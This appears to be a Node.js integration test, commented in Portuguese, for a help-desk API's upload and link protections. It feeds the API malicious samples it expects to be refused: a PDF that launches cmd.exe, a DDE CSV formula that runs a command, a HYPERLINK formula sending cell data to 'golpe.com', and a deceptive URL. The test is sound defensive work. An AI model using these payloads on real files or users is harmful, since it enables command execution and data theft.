// Proteção dos canais de atendimento: bombas e conteúdo ativo em arquivos (zip em camadas, executáveis, macros, PDF com JavaScript,
// CSV com fórmula perigosa), limites de arquivos recebidos por cliente (tamanho, tipo, por minuto, por dia) e lista de links permitidos.
// A API precisa rodar com: TELEGRAM_API_URL=http://localhost:4010. Roda depois do seed.
import { createRequire } from 'node:module';
import { PNG, startMock, TG_TOKEN, tgCalls } from './mock-servers.mjs';

const require = createRequire(new URL('../apps/api/package.json', import.meta.url));
const { Client } = require('pg');
const { Redis } = require('ioredis');
const API = process.env.API_URL ?? 'http://localhost:3001';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let fails = 0;
const check = (c, l) => { console.log(`${c ? 'OK  ' : 'FALHA'} ${l}`); if (!c) fails++; };
async function http(method, path, body, token, headers = {}) {
  const h = { ...headers };
  if (body !== undefined && !(body instanceof FormData)) h['Content-Type'] = 'application/json';
  if (token) h.Authorization = `Bearer ${token}`;
  for (let i = 0; ; i++) {
    const r = await fetch(API + path, { method, headers: h, body: body instanceof FormData ? body : body !== undefined ? JSON.stringify(body) : undefined });
    if (r.status === 429 && i < 4) { await sleep((Number(r.headers.get('retry-after')) || 15) * 1000 + 250); continue; }
    const t = await r.text(); let data; try { data = JSON.parse(t); } catch { data = t; }
    return { status: r.status, data };
  }
}
async function until(fn, ms = 8000) { const end = Date.now() + ms; for (;;) { const v = await fn(); if (v || Date.now() > end) return v; await sleep(150); } }
const login = async (email) => (await http('POST', '/api/auth/login', { email, password: process.env.SEED_PASSWORD })).data.accessToken;

await startMock(4010);
const db = new Client({ connectionString: process.env.DATABASE_URL });
await db.connect();
const admin = await login('admin@teste.invalid');
const sup = await login('supervisor@teste.invalid');
const ana = await login('ana@teste.invalid');
const KEY = (await http('GET', '/api/channels', undefined, admin)).data.find((c) => c.type === 'webchat').publicKey;
const sess = (await http('POST', `/api/public/webchat/${KEY}/session`, { name: 'Cliente Upload', email: 'upload@example.com' })).data;
await http('POST', '/api/public/webchat/messages', { body: 'Oi' }, sess.token);
await sleep(600);
const convId = (await db.query('SELECT id FROM conversations ORDER BY "createdAt" DESC LIMIT 1')).rows[0].id;

const le32 = (n) => { const b = Buffer.alloc(4); b.writeUInt32LE(n); return b; };
const le16 = (n) => { const b = Buffer.alloc(2); b.writeUInt16LE(n); return b; };
const zip = (entries) => {
  const cd = entries.map((e) => Buffer.concat([le32(0x02014b50), le16(20), le16(20), le16(e.flags ?? 0), le16(8), le32(0), le32(0), le32(10), le32(20), le16(e.name.length), le16(0), le16(0), le16(0), le16(0), le32(0), le32(0), Buffer.from(e.name)]));
  const cdBuf = Buffer.concat(cd);
  return Buffer.concat([Buffer.from([0x50, 0x4b, 3, 4]), Buffer.alloc(26), cdBuf, le32(0x06054b50), le16(0), le16(0), le16(entries.length), le16(entries.length), le32(cdBuf.length), le32(4 + 26), le16(0)]);
};
async function upload(buf, type, name) {
  const fd = new FormData();
  fd.append('file', new Blob([buf], { type }), name);
  fd.append('internal', 'true');
  return http('POST', `/api/conversations/${convId}/attachments`, fd, sup);
}
const DOCX = 'application/vnd.openxmlformats-officedocument.wordprocessingml.document';
const refused = (r, re) => r.status === 400 && re.test(JSON.stringify(r.data));
const passes = (r) => r.status === 200 || r.status === 201;

// ================= Bombas e conteúdo ativo nos arquivos =================
check(refused(await upload(zip([{ name: 'fatura.pdf.exe' }]), 'application/zip', 'a.zip'), /executável/), 'zip com programa (.exe) dentro é recusado');
check(refused(await upload(zip([{ name: 'LEIA-ME.js' }]), 'application/zip', 'b.zip'), /executável/), 'zip com script (.js) dentro é recusado');
check(refused(await upload(zip([{ name: 'camada2.zip' }]), 'application/zip', 'c.zip'), /dentro de outro compactado/), 'zip dentro de zip (bomba em camadas) é recusado');
check(refused(await upload(zip([{ name: 'segredo.txt', flags: 1 }]), 'application/zip', 'd.zip'), /senha/), 'zip protegido por senha (não dá para conferir) é recusado');
check(refused(await upload(zip([{ name: 'word/vbaProject.bin' }]), DOCX, 'e.docx'), /macros/), 'documento do Office com macros é recusado');
check(passes(await upload(zip([{ name: 'word/document.xml' }]), DOCX, 'f.docx')), 'documento do Office sem macros passa');
check(passes(await upload(zip([{ name: 'fotos/ferias.txt' }, { name: 'nota.pdf' }]), 'application/zip', 'g.zip')), 'zip comum passa');
const pdfWith = (extra) => Buffer.from(`%PDF-1.4\n1 0 obj<</Type/Catalog${extra}>>endobj\ntrailer<<>>\n%%EOF`);
check(passes(await upload(pdfWith(''), 'application/pdf', 'ok.pdf')), 'PDF normal passa');
check(refused(await upload(pdfWith('/OpenAction<</S/JavaScript/JS(app.alert(1))>>'), 'application/pdf', 'js.pdf'), /conteúdo ativo/), 'PDF com JavaScript é recusado');
check(refused(await upload(pdfWith('/OpenAction<</S/Launch/F(cmd.exe)>>'), 'application/pdf', 'launch.pdf'), /conteúdo ativo/), 'PDF que abre programa (Launch) é recusado');
check(refused(await upload(pdfWith('/Names<</EmbeddedFiles 2 0 R>>'), 'application/pdf', 'emb.pdf'), /conteúdo ativo/), 'PDF com arquivo embutido é recusado');
check(passes(await upload(Buffer.from('nome,valor\nAna,-5\nBia,10\n'), 'text/csv', 'ok.csv')), 'CSV normal (com número negativo) passa');
check(refused(await upload(Buffer.from("nome,valor\nAna,=cmd|' /C calc'!A0\n"), 'text/csv', 'dde.csv'), /fórmula perigosa/), 'CSV com fórmula que executa comando (DDE) é recusado');
check(refused(await upload(Buffer.from('a,b\n1,=HYPERLINK("http://golpe.com?x="&A1,"clique")\n'), 'text/csv', 'link.csv'), /fórmula perigosa/), 'CSV com fórmula que envia dados para fora é recusado');

// ================= Política da empresa (arquivos e links recebidos) =================
const base = { maxMB: 16, perMinute: 8, dailyMB: 200, allow: ['image', 'audio', 'video', 'document'], linksMode: 'off', domains: [] };
const put = (patch, tk = admin) => http('PUT', '/api/settings/inbound', { ...base, ...patch }, tk);
check((await http('GET', '/api/settings/inbound', undefined, ana)).status === 403, 'atendente não vê a política de entrada');
check((await put({}, ana)).status === 403, 'atendente não altera a política de entrada');
check((await put({ maxMB: 99 })).status === 400 && (await put({ domains: ['isso nao é domínio'] })).status === 400, 'política inválida é recusada');
const def = (await http('GET', '/api/settings/inbound', undefined, admin)).data;
check(def.links.mode === 'off' && def.files.perMinute === 8 && def.files.maxMB === 16 && def.files.dailyMB === 200, 'padrões: 8 arquivos por minuto, 200 MB por dia, 16 MB por arquivo, links livres');

const comercial = (await http('GET', '/api/departments', undefined, admin)).data.find((d) => d.name === 'Comercial');
const tg = await http('POST', '/api/channels', { type: 'telegram', name: 'Telegram Protegido', settings: { departmentMenu: false, defaultDepartmentId: comercial.id }, secrets: { botToken: TG_TOKEN } }, admin);
const TG_SECRET = tgCalls.find((c) => c.method === 'setWebhook').fields.secret_token;
let seq = 100;
const tgSend = (chat, message) => http('POST', `/api/webhooks/telegram/${tg.data.publicKey}`, {
  update_id: ++seq, message: { message_id: seq, chat: { id: chat, type: 'private', first_name: `Cliente${chat}` }, from: { id: chat, first_name: `Cliente${chat}` }, date: 1, ...message },
}, null, { 'X-Telegram-Bot-Api-Secret-Token': TG_SECRET });
const photo = (chat, caption) => tgSend(chat, { caption, photo: [{ file_id: `p${seq}`, file_size: PNG.length }] });
const chatConv = async (chat) => (await db.query(`SELECT c.id FROM conversations c JOIN contacts ct ON ct.id = c."contactId" WHERE ct."externalId" = $1 ORDER BY c."createdAt" DESC LIMIT 1`, [String(chat)])).rows[0];
const msgsOf = async (chat) => { const c = await until(() => chatConv(chat)); return (await http('GET', `/api/conversations/${c.id}/messages`, undefined, admin)).data; };

// ---- Arquivos por minuto
await put({ perMinute: 2 });
for (let i = 0; i < 4; i++) await photo(8001, `foto ${i}`);
await until(async () => (await msgsOf(8001)).filter((m) => m.senderType === 'contact').length >= 4);
let m1 = await msgsOf(8001);
check(m1.filter((m) => m.senderType === 'contact' && m.media).length === 2, 'limite por minuto: só 2 das 4 fotos entram');
check(m1.some((m) => m.internal && /Arquivo recusado: muitos arquivos em pouco tempo/.test(m.body)), 'o atendente vê o aviso do arquivo recusado, com o motivo');
check(m1.filter((m) => m.senderType === 'contact' && /^foto/.test(m.body)).length === 4, 'o texto/legenda das mensagens com arquivo recusado não se perde');
await photo(8002, 'outro cliente');
check((await msgsOf(8002)).some((m) => m.senderType === 'contact' && m.media), 'o limite é por cliente: outro cliente envia normalmente');

// ---- Tipos aceitos
await put({ perMinute: 0, allow: ['document'] });
await photo(8003, 'imagem não aceita');
await until(async () => (await msgsOf(8003)).some((m) => m.internal && /Arquivo recusado/.test(m.body)));
const m3 = await msgsOf(8003);
check(m3.some((m) => m.internal && /não é aceito neste atendimento/.test(m.body)) && !m3.some((m) => m.senderType === 'contact' && m.media), 'tipo fora da lista de aceitos é recusado');

// ---- Cota diária por cliente (a foto de teste é minúscula: o consumo do dia é preenchido direto no Redis)
await put({ perMinute: 0, allow: base.allow, dailyMB: 1 });
await photo(8006, 'primeira do dia');
await until(async () => (await msgsOf(8006)).some((m) => m.media));
const ct6 = (await db.query(`SELECT id FROM contacts WHERE "externalId" = '8006'`)).rows[0];
const redis = new Redis(process.env.REDIS_URL);
await redis.set(`inb:b:${ct6.id}:${new Date().toISOString().slice(0, 10)}`, String(2 * 1048576), 'EX', 600);
await photo(8006, 'estourou a cota');
await until(async () => (await msgsOf(8006)).some((m) => m.internal && /cota diária/.test(m.body)));
const m6 = await msgsOf(8006);
check(m6.some((m) => m.internal && /cota diária de arquivos do cliente esgotada \(1 MB\)/.test(m.body)) && m6.filter((m) => m.media).length === 1, 'cota diária por cliente: depois de estourar, o arquivo é recusado');
await redis.quit();

// ---- Lista de links permitidos
await put({ perMinute: 0, dailyMB: 0, linksMode: 'whitelist', domains: ['https://www.Exemplo.com.br/qualquer', 'parceiro.com'] });
const cfg = (await http('GET', '/api/settings/inbound', undefined, admin)).data;
check(cfg.links.mode === 'whitelist' && cfg.links.domains.join() === 'exemplo.com.br,parceiro.com', 'domínios normalizados (sem www, sem caminho, minúsculos)');
await tgSend(8004, { text: 'Fatura em https://exemplo.com.br/fatura/123 e também bit.ly/xYz9 por favor' });
await tgSend(8004, { text: 'Clique https://exemplo.com.br@golpe-banco.com/login agora' });
await tgSend(8004, { text: 'Veja loja.parceiro.com/produto, www.parceiro.com e contato@gmail.com' });
await tgSend(8004, { text: 'Acesse http://192.168.0.5/admin' });
await until(async () => (await msgsOf(8004)).filter((m) => m.senderType === 'contact').length >= 4);
const m4 = (await msgsOf(8004)).filter((m) => m.senderType === 'contact').map((m) => m.body);
check(m4[0] === 'Fatura em https://exemplo.com.br/fatura/123 e também [link removido: bit.ly] por favor', 'link permitido fica; encurtador fora da lista é removido');
check(m4[1] === 'Clique [link removido: golpe-banco.com] agora', 'truque "confiavel.com@golpe.com": vale o domínio de verdade e é removido');
check(m4[2] === 'Veja loja.parceiro.com/produto, www.parceiro.com e contato@gmail.com', 'subdomínio, www e e-mail passam sem mexer');
check(m4[3] === 'Acesse [link removido: 192.168.0.5]', 'link com IP é removido');
const m4all = await msgsOf(8004);
check(m4all.some((m) => m.internal && /Link removido da mensagem.*bit\.ly/.test(m.body)), 'o atendente vê qual link foi removido');
check(m4all.every((m) => !m.body || !/golpe-banco\.com\/login/.test(m.body)), 'o endereço do golpe não aparece como link clicável em lugar nenhum');
await put({ perMinute: 0, dailyMB: 0, linksMode: 'off' });
await tgSend(8005, { text: 'Qualquer link: https://qualquer.com/x' });
await until(async () => (await msgsOf(8005)).some((m) => m.senderType === 'contact'));
check((await msgsOf(8005)).some((m) => m.body === 'Qualquer link: https://qualquer.com/x'), 'com a lista desligada, os links passam intactos');
check((await db.query(`SELECT count(*)::int n FROM audit_logs WHERE action = 'settings.inbound'`)).rows[0].n >= 3, 'mudanças da política ficam na auditoria');

await db.end();
console.log(fails ? `\n${fails} falha(s)` : '\nTodos os testes de proteção dos canais passaram.');
process.exit(fails ? 1 : 0);
